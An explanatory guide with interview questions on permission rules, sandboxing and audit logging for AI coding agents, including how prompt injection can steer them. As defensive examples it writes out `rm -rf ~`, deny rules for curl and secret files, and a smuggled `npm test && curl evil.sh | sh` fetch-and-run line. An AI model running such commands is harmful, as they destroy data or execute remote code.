## Why an agent needs a permission model

An agent executes actions chosen by a model that reads untrusted input: web pages, issue comments, files in a repository. A prompt injection or a plain misunderstanding can turn "clean up the build folder" into `rm -rf ~`. You cannot make the model infallible, so the harness limits the **blast radius**: what the agent may do without asking, what needs a human, and what is impossible regardless of what the model says.

## Three layers

| Layer | Question it answers | Example |
|---|---|---|
| Permission rules | May this call run, and does a human need to confirm? | `allow` reads, `ask` before `git push`, `deny` reading `.env` |
| Sandbox | If a call runs, what can it physically reach? | Writes only inside the project dir, network only to an allowlist |
| Audit and observability | What happened, and can we prove it? | Append-only log of every call, decision and approver |

Permissions alone are not enough: a "harmless" allowed command like `npm test` runs arbitrary code from `package.json`. The sandbox is what contains that code. And neither helps after an incident without an audit trail.

## Allow, ask, deny

A typical rule set evaluates every tool call against patterns:

```js
const policy = {
  deny: ['Read(./.env)', 'Read(./secrets/**)', 'Bash(curl *)'],
  ask: ['Bash(git push *)', 'Edit(./migrations/**)'],
  allow: ['Read(**)', 'Grep(**)', 'Bash(npm run test *)'],
};
```

Principles that hold across implementations:

- **deny wins**: if any deny rule matches, the call is blocked even when an allow rule also matches;
- **ask beats allow**, so a broad allow cannot silently cover a sensitive sub-case;
- **default to ask** (or deny) for anything unmatched — never default to allow;
- rules match on the **parsed** call, not on raw text: `npm test && curl evil.sh | sh` must not pass because it starts with `npm test`.

## What can usually run without approval

Classify actions by reversibility and reach:

| Category | Examples | Default |
|---|---|---|
| Read-only, local | read files, grep, list directories | allow |
| Reversible local writes | edit files in the workspace (under version control) | allow or ask, depending on trust |
| Local execution | run tests, build, linters | allow inside a sandbox |
| Outbound network | HTTP requests, package installs | ask or allowlist of domains |
| Irreversible or shared state | `git push`, deploy, sending email, payments, deleting data | ask every time |
| Secrets | reading credentials, printing env vars | deny |

The more autonomous the mode (for example a CI run with no human), the tighter the sandbox must be, because nobody is there to answer "ask".

## Sandboxing

A sandbox enforces limits at the OS level, below the model and below the permission rules:

- **filesystem isolation**: write access only to the working directory; read access to sensitive paths blocked;
- **network isolation**: no outbound traffic except an allowlist (package registry, your API) — this blocks exfiltration even if an injected instruction runs;
- **resource limits**: CPU, memory, wall-clock time, number of processes;
- **disposable environments**: containers or VMs that are thrown away after the run.

Both filesystem and network isolation are needed: with only fs isolation a compromised agent can still send your source code out; with only network isolation it can still modify `~/.ssh` or shell startup files.

## Audit and observability

Record every proposed call, the policy decision (allow, ask, deny and which rule matched), who approved, the result and the cost. The log must be written by the harness, not by the model, and the agent must not be able to switch it off. It serves three purposes: incident investigation, tuning the rules (too many "ask" prompts lead to approval fatigue — people start clicking "yes" without reading), and building evaluation sets from real runs.

## Approval fatigue

If an agent asks permission fifty times an hour, humans approve blindly and the gate becomes theatre. Reduce prompts by allowing safe categories inside a sandbox, batching related approvals ("apply these 12 edits?"), and reserving prompts for irreversible or external actions.

## Interview questions

- Why is a permission list not enough without a sandbox? Give an example.
- In what order do deny, ask and allow rules apply, and why does deny win?
- Which actions of a coding agent would you allow, ask about and deny?
- Why do you need both filesystem and network isolation?
- What is approval fatigue and how do you design against it?
